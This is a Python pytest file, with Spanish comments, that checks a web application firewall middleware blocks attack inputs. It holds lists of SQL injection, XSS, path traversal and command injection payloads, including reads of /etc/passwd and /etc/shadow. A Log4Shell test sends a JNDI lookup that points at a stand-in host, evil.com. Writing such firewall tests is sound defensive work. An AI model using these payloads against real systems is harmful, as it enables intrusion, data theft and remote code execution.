"""Tests del middleware WAFMiddleware."""
import pytest
from unittest.mock import AsyncMock, patch
from starlette.testclient import TestClient
from starlette.applications import Starlette
from starlette.responses import JSONResponse
from starlette.routing import Route

from app.middleware.waf import WAFMiddleware, WAF_RULES


def probe(request):
    return JSONResponse({"status": "ok"})


def build_waf_app():
    app = Starlette(routes=[Route("/probe", probe)])
    app.add_middleware(WAFMiddleware)
    return app


# ─── Tests de detección de payloads ──────────────────────────────────────────

SQL_INJECTION_PAYLOADS = [
    "' OR '1'='1",
    "1; DROP TABLE users",
    "UNION SELECT * FROM information_schema.tables",
    "' AND SLEEP(5)--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "javascript:alert(document.cookie)",
    "<img src=x onerror=alert(1)>",
    "<iframe src='evil.com'>",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../../etc/passwd",
    "%2e%2e/etc/shadow",
    "/proc/self/environ",
]

COMMAND_INJECTION_PAYLOADS = [
    "; ls -la",
    "| cat /etc/passwd",
    "`whoami`",
    "$(id)",
]


@pytest.mark.parametrize("payload", SQL_INJECTION_PAYLOADS)
def test_sql_injection_blocked(payload):
    with patch("app.middleware.waf.WAFMiddleware._log_event", new_callable=AsyncMock), \
         patch("app.middleware.waf.WAFMiddleware._auto_block_ip", new_callable=AsyncMock):
        app = build_waf_app()
        client = TestClient(app, raise_server_exceptions=False)
        response = client.get(f"/probe?q={payload}")
        assert response.status_code == 403
        assert response.json()["rule"] == "SQL_INJECTION"


@pytest.mark.parametrize("payload", XSS_PAYLOADS)
def test_xss_blocked(payload):
    with patch("app.middleware.waf.WAFMiddleware._log_event", new_callable=AsyncMock), \
         patch("app.middleware.waf.WAFMiddleware._auto_block_ip", new_callable=AsyncMock):
        app = build_waf_app()
        client = TestClient(app, raise_server_exceptions=False)
        response = client.get(f"/probe?q={payload}")
        assert response.status_code == 403
        assert response.json()["rule"] == "XSS"


@pytest.mark.parametrize("payload", PATH_TRAVERSAL_PAYLOADS)
def test_path_traversal_blocked(payload):
    with patch("app.middleware.waf.WAFMiddleware._log_event", new_callable=AsyncMock), \
         patch("app.middleware.waf.WAFMiddleware._auto_block_ip", new_callable=AsyncMock):
        app = build_waf_app()
        client = TestClient(app, raise_server_exceptions=False)
        response = client.get(f"/probe?path={payload}")
        assert response.status_code == 403
        assert response.json()["rule"] == "PATH_TRAVERSAL"


def test_clean_request_passes():
    app = build_waf_app()
    client = TestClient(app, raise_server_exceptions=False)
    response = client.get("/probe?q=hello+world")
    assert response.status_code == 200


def test_log4shell_blocked():
    with patch("app.middleware.waf.WAFMiddleware._log_event", new_callable=AsyncMock), \
         patch("app.middleware.waf.WAFMiddleware._auto_block_ip", new_callable=AsyncMock):
        app = build_waf_app()
        client = TestClient(app, raise_server_exceptions=False)
        response = client.get("/probe", headers={"User-Agent": "${jndi:ldap://evil.com/a}"})
        assert response.status_code == 403
        assert response.json()["rule"] == "LOG4SHELL"
